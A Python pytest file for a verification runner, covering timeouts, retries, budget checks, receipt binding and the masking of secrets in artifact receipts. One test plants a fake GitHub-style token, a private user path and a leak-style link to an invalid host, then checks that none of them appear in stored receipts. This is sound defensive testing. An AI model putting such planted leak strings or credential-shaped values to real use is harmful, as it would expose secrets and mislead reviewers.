    challenge_plan = _plan()
    result = run(
        _request(challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is expected_complete
    assert [attempt.status for attempt in result.attempts] == [
        "passed",
        "passed",
        expected_last_status,
    ]
    assert result.attempts[2].steps == challenge_plan.challenge.arms[2].steps
    assert len(result.attempts[2].effects) == len(challenge_plan.challenge.arms[2].steps)
    assert len(adapter.sessions) == 3
    assert all(session.released == 1 for session in adapter.sessions)


def test_timeout_error_during_perform_preserves_prior_arm_and_partial_steps() -> None:
    clock = FakeClock()

    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        if arm_index == 2 and step_index == 2:
            clock.advance(601.0)
            raise TimeoutError("step timed out")
        return Effect("read", step)

    adapter = FakeAdapter("primary", on_perform=on_perform)
    challenge_plan = _plan(write=True)
    result = run(
        _request(challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    arm1_step = challenge_plan.challenge.arms[0].steps[0]
    arm2_first_step = challenge_plan.challenge.arms[1].steps[0]
    assert result.attempts[0].steps == (arm1_step,)
    assert result.attempts[0].effects == (Effect("read", arm1_step),)
    assert result.attempts[1].steps == (arm2_first_step,)
    assert result.attempts[1].effects == (Effect("read", arm2_first_step),)
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)


@pytest.mark.parametrize("phase", ["open", "reset", "read_state", "release"])
def test_timeout_error_across_session_lifecycle_preserves_prior_attempts(phase: str) -> None:
    def fail_arm_two(arm_index: int) -> None:
        if arm_index == 2:
            raise TimeoutError(f"{phase} timed out")

    adapter = FakeAdapter(
        "primary",
        on_open=fail_arm_two if phase == "open" else None,
        on_reset=fail_arm_two if phase == "reset" else None,
        on_read_state=fail_arm_two if phase == "read_state" else None,
        on_release=fail_arm_two if phase == "release" else None,
    )
    challenge_plan = _plan()
    result = run(
        _request(challenge_plan=challenge_plan),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    if phase == "open":
        assert len(adapter.sessions) == 1
        assert result.attempts[1].steps == ()
        assert result.attempts[1].effects == ()
    else:
        assert len(adapter.sessions) == 2
        if phase == "release":
            assert result.attempts[1].steps == challenge_plan.challenge.arms[1].steps
            assert len(result.attempts[1].effects) == len(challenge_plan.challenge.arms[1].steps)
        else:
            assert result.attempts[1].steps == ()
            assert result.attempts[1].effects == ()
    assert all(session.released == 1 for session in adapter.sessions)


@pytest.mark.parametrize(
    ("state_advance", "eq_advance", "expected_arm2_performed", "expected_statuses", "expected_complete"),
    [
        (599.999, 0.002, False, ["passed", "timeout"], False),
        (599.999, 0.001, False, ["passed", "timeout"], False),
        (599.998, 0.001, True, ["passed", "passed", "passed"], True),
    ],
)
def test_budget_rechecked_after_reset_state_comparison_before_first_step(
    state_advance: float,
    eq_advance: float,
    expected_arm2_performed: bool,
    expected_statuses: list[str],
    expected_complete: bool,
) -> None:
    clock = FakeClock()

    class Value:
        def __init__(self, arm_index: int) -> None:
            self.arm_index = arm_index

        def __eq__(self, other: object) -> bool:
            if not isinstance(other, Value):
                return NotImplemented
            if self.arm_index == 2:
                clock.advance(eq_advance)
            return True

    seen_arms: set[int] = set()

    def state_for_arm(arm_index: int) -> Mapping[str, object]:
        if arm_index == 2 and arm_index not in seen_arms:
            clock.advance(state_advance)
        seen_arms.add(arm_index)
        return {"data": Value(arm_index)}

    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        return Effect("local-write", step)

    adapter = FakeAdapter("primary", state_for_arm=state_for_arm, on_perform=on_perform)
    challenge_plan = _plan(write=True)
    result = run(
        _request(challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is expected_complete
    assert [attempt.status for attempt in result.attempts] == expected_statuses
    arm2_performs = [call for call in adapter.calls if call[0] == "perform" and call[1] == 2]
    if expected_arm2_performed:
        assert len(arm2_performs) == len(challenge_plan.challenge.arms[1].steps)
        assert result.attempts[1].steps == challenge_plan.challenge.arms[1].steps
        assert result.attempts[1].effects == tuple(
            Effect("local-write", step) for step in challenge_plan.challenge.arms[1].steps
        )
    else:
        assert arm2_performs == []
        assert result.attempts[1].steps == ()
        assert result.attempts[1].effects == ()
    assert all(session.released == 1 for session in adapter.sessions)


def test_attempt_binds_actions_state_effects_masked_artifacts_environment_revision_and_elapsed(
    tmp_path: Path,
) -> None:
    snapshot, case, view = _intent_case_and_view()
    store = FileStore(tmp_path)
    clock = FakeClock(start=100.0)
    counts: dict[int, int] = {}
    planted_path = f"/Users/alice/private/grants.db"
    planted_tmp = f"{tmp_path}/fixture/state.db"
    planted_token = "ghp_1234567890abcdef123456"
    payload = b"synthetic-grant-snapshot"

    def on_reset(session_index: int) -> None:
        counts[session_index] = 0

    def state_for_arm(session_index: int) -> Mapping[str, object]:
        return {"persisted_count": counts.get(session_index, 0)}

    def on_perform(session_index: int, step_index: int, step: str) -> Effect:
        clock.advance(12.5)
        if session_index == 1 and step_index == 1:
            counts[session_index] = 1
            return Effect(
                "local-write",
                f"saved {planted_path} and {planted_tmp} with {planted_token}",
                artifact=payload,
            )
        if session_index == 2 and step_index == 1:
            counts[session_index] = 1
            return Effect(
                "local-write",
                "raw link //internal.invalid/leak?secret=1",
                artifact=b"arm-two-payload",
            )
        if session_index == 3 and step_index == 2:
            counts[session_index] = 1
        return Effect("local-write", f"ok:{step}")

    adapter = FakeAdapter(
        "primary",
        on_reset=on_reset,
        state_for_arm=state_for_arm,
        on_perform=on_perform,
    )
    challenge_plan = _plan(write=True)
    result = run(
        _request(
            adapter="primary",
            case=case,
            view=view,
            challenge_plan=challenge_plan,
            snapshot=snapshot,
            store=store,
            clock=clock,
        ),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is True
    assert result.rehearsal is True
    assert result.first_failure is None
    assert len(result.attempts) == 3

    first = result.attempts[0]
    assert first.arm == challenge_plan.challenge.arms[0].id
    assert first.index == 1
    assert first.status == "passed"
    assert first.persisted == "held"
    assert first.steps == challenge_plan.challenge.arms[0].steps
    assert first.before == {"persisted_count": 0}
    assert first.after == {"persisted_count": 1}
    assert first.effects == (
        Effect("local-write", f"saved {planted_path} and {planted_tmp} with {planted_token}"),
    )
    assert first.effects[0].artifact is None
    assert first.environment == RunEnvironment(
        adapter="primary",
        permitted=view.environment.permitted,
        simulated=view.environment.simulated,
        fixtures=view.environment.fixtures,
    )
    assert first.revision == SUBJECT.head
    assert first.intent_revision == case.revision
    assert first.elapsed_seconds == pytest.approx(12.5)
    assert first.unavailable == ()

    assert len(first.artifacts) == 1
    artifact = first.artifacts[0]
    assert isinstance(artifact, Artifact)
    assert artifact.status == "verified"
    receipt = artifact.receipt
    assert receipt.issue_key == case.parent
    assert receipt.intent_revision == case.revision
    assert receipt.requirement_id == case.requirement
    assert receipt.tested_head == SUBJECT.head
    assert receipt.environment == "primary"
    assert receipt.kind == "test-result"
    assert receipt.sha256 == hashlib.sha256(payload).hexdigest()
    assert re.fullmatch(r"journey-run/[0-9a-f]{32}", receipt.object_key)
    assert store.fetch(receipt.object_key) == payload
    for leaked in (planted_path, "/Users/", "alice", str(tmp_path), planted_token, "ghp_", first.arm):
        assert leaked not in receipt.object_key
        assert leaked not in receipt.observation

    fallback_receipt = result.attempts[1].artifacts[0].receipt
    assert result.attempts[1].artifacts[0].status == "verified"
    assert fallback_receipt.observation == "[masked]"

    read_only_plan = _plan(write=False)
    ro_adapter = FakeAdapter("primary", effects=frozenset({"read"}))
    ro_result = run(
        _request(adapter="primary", challenge_plan=read_only_plan),
        Registry.from_adapters((ro_adapter,)),
    )
    assert ro_result.complete is True
    assert all(attempt.persisted is None for attempt in ro_result.attempts)


def test_failed_attempt_survives_a_successful_retry() -> None:
    counts: dict[int, int] = {}

    def on_reset(session_index: int) -> None:
        counts[session_index] = 0

    def state_for_arm(session_index: int) -> Mapping[str, object]:
        return {"persisted_count": counts.get(session_index, 0)}

    def on_perform(session_index: int, step_index: int, step: str) -> Effect:
        if session_index == 1:
            counts[session_index] = 2
            return Effect("local-write", "duplicate grant", artifact=b"attempt-1")
        if step_index == 1:
            counts[session_index] = 1
        return Effect("local-write", f"ok:{step}", artifact=f"session-{session_index}-{step_index}".encode())

    adapter = FakeAdapter(
        "primary",
        on_reset=on_reset,
        state_for_arm=state_for_arm,
        on_perform=on_perform,
    )
    challenge_plan = _plan(write=True)
    store = DictStore()
    result = run(
        _request(adapter="primary", challenge_plan=challenge_plan, store=store),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is True
    assert len(result.attempts) == 4
    assert len(adapter.sessions) == 4
    assert all(session.released == 1 for session in adapter.sessions)

    first, retry = result.attempts[0], result.attempts[1]
    assert first.arm == challenge_plan.challenge.arms[0].id
    assert first.index == 1
    assert first.status == "passed"
    assert first.persisted == "broken"
    assert first.phase == "control" and first.material_failure
    assert first.before == {"persisted_count": 0}
    assert first.after == {"persisted_count": 2}

    assert retry.arm == first.arm
    assert retry.index == 2
    assert retry.status == "passed"
    assert retry.persisted == "held"
    assert retry.phase == "reproduction" and not retry.material_failure
    assert retry.before == {"persisted_count": 0}
    assert retry.after == {"persisted_count": 1}
    assert result.first_failure == first
    assert first.artifacts[0].receipt.object_key != retry.artifacts[0].receipt.object_key

    always_broken_counts: dict[int, int] = {}

    def broken_reset(session_index: int) -> None:
        always_broken_counts[session_index] = 0

    def broken_state(session_index: int) -> Mapping[str, object]:
        return {"persisted_count": always_broken_counts.get(session_index, 0)}

    def broken_perform(session_index: int, step_index: int, step: str) -> Effect:
        always_broken_counts[session_index] = 2
        return Effect("local-write", "always duplicate")

    bounded_adapter = FakeAdapter(
        "primary",
        on_reset=broken_reset,
        state_for_arm=broken_state,
        on_perform=broken_perform,
    )
    single_arm_plan = replace(
        challenge_plan,
        challenge=replace(challenge_plan.challenge, arms=(challenge_plan.challenge.arms[0],)),
    )
    bounded_result = run(
        _request(adapter="primary", challenge_plan=single_arm_plan),
        Registry.from_adapters((bounded_adapter,)),
    )
    assert len(bounded_result.attempts) == ATTEMPTS_PER_ARM == 2
    assert [attempt.index for attempt in bounded_result.attempts] == [1, 2]
    assert bounded_result.first_failure == bounded_result.attempts[0]


def test_missing_proof_and_unavailable_dependency_stay_explicit() -> None:
    challenge_plan = _plan(write=True)
    single_arm_plan = replace(
        challenge_plan,
        challenge=replace(challenge_plan.challenge, arms=(challenge_plan.challenge.arms[0],)),
    )

    class AbsentStore:
        def put(self, key: str, data: bytes) -> None:
            return None

        def fetch(self, key: str) -> bytes | None:
            return None

    class TamperedStore(DictStore):
        def fetch(self, key: str) -> bytes | None:
            stored = super().fetch(key)
            return None if stored is None else stored + b"-tampered"

    def make_counting_adapter(*, artifact: bytes | None = b"proof") -> FakeAdapter:
        counts: dict[int, int] = {}

        def on_reset(session_index: int) -> None:
            counts[session_index] = 0

        def state_for_arm(session_index: int) -> Mapping[str, object]:
            return {"persisted_count": counts.get(session_index, 0)}

        def on_perform(session_index: int, step_index: int, step: str) -> Effect:
            counts[session_index] = 1
            return Effect("local-write", f"ok:{step}", artifact=artifact)

        return FakeAdapter(
            "primary",
            on_reset=on_reset,
            state_for_arm=state_for_arm,
            on_perform=on_perform,
        )

    absent_result = run(
        _request(challenge_plan=single_arm_plan, store=AbsentStore()),
        Registry.from_adapters((make_counting_adapter(),)),
    )
    assert absent_result.attempts[0].artifacts[0].status == "absent"
    assert absent_result.attempts[0].persisted == "unproven"

    tampered_result = run(
        _request(challenge_plan=single_arm_plan, store=TamperedStore()),
        Registry.from_adapters((make_counting_adapter(),)),
    )
    assert tampered_result.attempts[0].artifacts[0].status == "digest-mismatch"
    assert tampered_result.attempts[0].persisted == "unproven"

    missing_count_result = run(
        _request(challenge_plan=single_arm_plan),
        Registry.from_adapters((FakeAdapter("primary"),)),
    )
    assert missing_count_result.attempts[0].persisted == "unproven"

    bool_count_adapter = FakeAdapter(
        "primary",
        state_for_arm=lambda _index: {"persisted_count": True},
    )
    bool_count_result = run(
        _request(challenge_plan=single_arm_plan),
        Registry.from_adapters((bool_count_adapter,)),
    )
    assert bool_count_result.attempts[0].persisted == "unproven"

    def raise_unavailable(session_index: int, step_index: int, step: str) -> Effect:
        raise Unavailable("sqlite")

    unavailable_adapter = FakeAdapter("primary", on_perform=raise_unavailable)
    unavailable_result = run(
        _request(challenge_plan=single_arm_plan),
        Registry.from_adapters((unavailable_adapter,)),
    )
    assert unavailable_result.complete is False
    assert unavailable_result.first_failure is None
    assert len(unavailable_result.attempts) == 2
    for attempt in unavailable_result.attempts:
        assert attempt.status == "unavailable"
        assert attempt.phase == "control" and not attempt.material_failure
        assert attempt.unavailable == ("sqlite",)
        assert attempt.persisted == "unproven"
    assert all(session.released == 1 for session in unavailable_adapter.sessions)

    sim_snapshot, sim_case, sim_view = _intent_case_and_view(
        environment=Environment(permitted=(), simulated=("sqlite",), fixtures=("network-fault",))
    )
    sim_result = run(
        _request(
            case=sim_case,
            view=sim_view,
            snapshot=sim_snapshot,
            challenge_plan=single_arm_plan,
        ),
        Registry.from_adapters((make_counting_adapter(),)),
    )
    assert sim_result.attempts[0].environment.simulated == ("sqlite",)
    assert sim_result.attempts[0].persisted == "unproven"

    all_attempts = (
        *absent_result.attempts,
        *tampered_result.attempts,
        *missing_count_result.attempts,
        *bool_count_result.attempts,
        *unavailable_result.attempts,
        *sim_result.attempts,
    )
    assert not any(attempt.status == "passed" and attempt.persisted == "held" for attempt in all_attempts)


def test_synthetic_account_flow_persists_a_single_grant() -> None:
    class SyntheticAccountSession:
        def __init__(self, adapter: SyntheticAccountAdapter) -> None:
            self._adapter = adapter
            self._grants: dict[str, str] = {}
            self._pending_key: str | None = None
            self.released = 0
            self.adverse_retry_count: int | None = None

        def reset(self) -> None:
            self._grants.clear()
            self._pending_key = None

        def read_state(self) -> Mapping[str, object]:
            return {
                "persisted_count": len(self._grants),
                "grants": tuple(sorted(self._grants)),
            }

        def perform(self, step: str) -> Effect:
            if step == "Submit the write with the network healthy.":
                self._grants.setdefault("grant-key-1", "member-1")
                return Effect("local-write", "grant committed", artifact=b"control-committed")
            if step == "Submit the write and let it commit.":
                self._pending_key = "grant-key-1"
                self._grants.setdefault(self._pending_key, "member-1")
                return Effect("local-write", "grant committed before reply drop", artifact=b"adverse-committed")
            if step == "Drop the write's reply.":
                return Effect("read", "reply dropped; client sees unconfirmed", artifact=b"reply-dropped")
            if step == "Make the follow-up status check time out so it is inconclusive.":
                return Effect("read", "status check inconclusive", artifact=b"status-inconclusive")
            if step == "Fail the write before it commits and drop its reply.":
                self._pending_key = "grant-key-1"
                return Effect("read", "pre-commit failure; no row written", artifact=b"pre-commit-fail")
            if step == "Retry from what the user sees.":
                key = self._pending_key or "grant-key-1"
                already_present = key in self._grants
                self._grants.setdefault(key, "member-1")
                if already_present:
                    self.adverse_retry_count = len(self._grants)
                return Effect("local-write", "idempotent retry confirmed single grant", artifact=b"retry-confirmed")
            raise AssertionError(f"unexpected step: {step}")

        def release(self) -> None:
            self.released += 1

    class SyntheticAccountAdapter:
        name = "synthetic-account"
        isolated = True
        effects = SAFE_EFFECTS

        def __init__(self) -> None:
            self.sessions: list[SyntheticAccountSession] = []

        def open(self, target: Target, fixtures: frozenset[str], brief: VerifierBrief) -> SyntheticAccountSession:
            session = SyntheticAccountSession(self)
            self.sessions.append(session)
            return session

    adapter = SyntheticAccountAdapter()
    challenge_plan = _plan(write=True)
    store = DictStore()
    result = run(
        _request(adapter=adapter.name, challenge_plan=challenge_plan, store=store),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is True
    assert result.rehearsal is True
    assert result.first_failure is None
    assert len(result.attempts) == 3
    assert len(adapter.sessions) == 3
    assert all(session.released == 1 for session in adapter.sessions)

    for attempt in result.attempts:
        assert attempt.status == "passed"
        assert attempt.persisted == "held"
        assert attempt.before == {"persisted_count": 0, "grants": ()}
        assert attempt.after == {"persisted_count": 1, "grants": ("grant-key-1",)}
        assert attempt.artifacts
        assert all(artifact.status == "verified" for artifact in attempt.artifacts)

    adverse_session = adapter.sessions[1]
    assert adverse_session.adverse_retry_count == 1
    assert adverse_session.read_state() == {"persisted_count": 1, "grants": ("grant-key-1",)}


def test_misleading_second_failure_does_not_replace_the_first() -> None:
    counts: dict[int, int] = {}

    def on_reset(session_index: int) -> None:
        counts[session_index] = 0

    def state_for_arm(session_index: int) -> Mapping[str, object]:
        return {"persisted_count": counts.get(session_index, 0)}

    def on_perform(session_index: int, step_index: int, step: str) -> Effect:
        if session_index == 1:
            counts[session_index] = 2
            return Effect("local-write", "duplicate grant persisted", artifact=b"duplicate-grant")
        if session_index == 2:
            raise Unavailable("sqlite")
        if step_index == 1:
            counts[session_index] = 1
        return Effect("local-write", f"ok:{step}")

    adapter = FakeAdapter(
        "primary",
        on_reset=on_reset,
        state_for_arm=state_for_arm,
        on_perform=on_perform,
    )
    challenge_plan = _plan(write=True)
    result = run(
        _request(adapter="primary", challenge_plan=challenge_plan),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert len(result.attempts) == 4
    first, retry = result.attempts[0], result.attempts[1]

    assert first.index == 1
    assert first.status == "passed"
    assert first.persisted == "broken"
    assert first.before == {"persisted_count": 0}
    assert first.after == {"persisted_count": 2}

    assert retry.arm == first.arm
    assert retry.index == 2
    assert retry.status == "unavailable"
    assert retry.unavailable == ("sqlite",)
    assert retry.persisted == "unproven"

    assert result.first_failure == first
    assert result.first_failure != retry
    assert all(session.released == 1 for session in adapter.sessions)
